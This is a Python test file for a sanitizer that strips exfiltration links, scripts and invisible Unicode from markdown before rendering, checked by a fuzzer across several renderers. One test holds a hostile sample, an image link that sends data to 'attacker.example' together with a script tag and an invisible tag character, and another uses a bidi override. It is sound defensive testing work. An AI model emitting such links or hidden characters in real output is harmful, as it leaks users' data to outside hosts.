"""Disarm-vs-renderer fuzzer: real renderers, frozen HTML oracle; known findings are pinned, new ones fail."""
import pytest

from airlock.disarm import disarm_text
from eval.fuzz import disarm_fuzz

LINKIFY = {"markdown-it-py/gfm-like", "markdown-it-py/html+linkify"}
KNOWN_VISIBLE_LOSS = "lost visible text VISn"       # over-removal of a malformed reference-definition line


@pytest.fixture(scope="module")
def res():
    return disarm_fuzz.run(500, seed=5)


def test_renderers_installed(res):
    assert len(res["renderers"]) >= 3 and "mistune" in res["renderers"] and res["headless_browser"] is False


def test_no_fetchable_active_or_unicode_survivor_except_documented(res):
    for f in res["findings"]:
        if f["finding"] == KNOWN_VISIBLE_LOSS:
            continue
        # the only documented survivor: protocol-relative `//host` autolinked by linkify-enabled renderers
        assert set(f["renderers"]) <= LINKIFY, f
    assert not [f for f in res["findings"] if any(k in f["finding"] for k in ("unicode tag", "bidi", "zero-width"))]


def test_oracle_can_fail_on_a_broken_disarm(monkeypatch):
    rends = disarm_fuzz.renderers()
    monkeypatch.setattr(disarm_fuzz, "disarm_text", lambda pid, t, **k: (t, (), []))
    bad = disarm_fuzz.check("![VIS0](https://attacker.example/c?d=S) <script>x</script>\U000E0041", ["VIS0"], rends)
    assert bad and any("fetchable" in p or "unicode tag" in p for ps in bad.values() for p in ps)


def test_oracle_accepts_clean_output():
    rends = disarm_fuzz.renderers()
    assert disarm_fuzz.check("plain VIS0 text and **bold**", ["VIS0"], rends) == {}


def test_disarm_keeps_visible_text():
    out, _r, _x = disarm_text("p", "[VIS1](https://a.example/x) and ![VIS2](https://a.example/y)‮")
    assert "VIS1" in out and "VIS2" in out and "https://" not in out
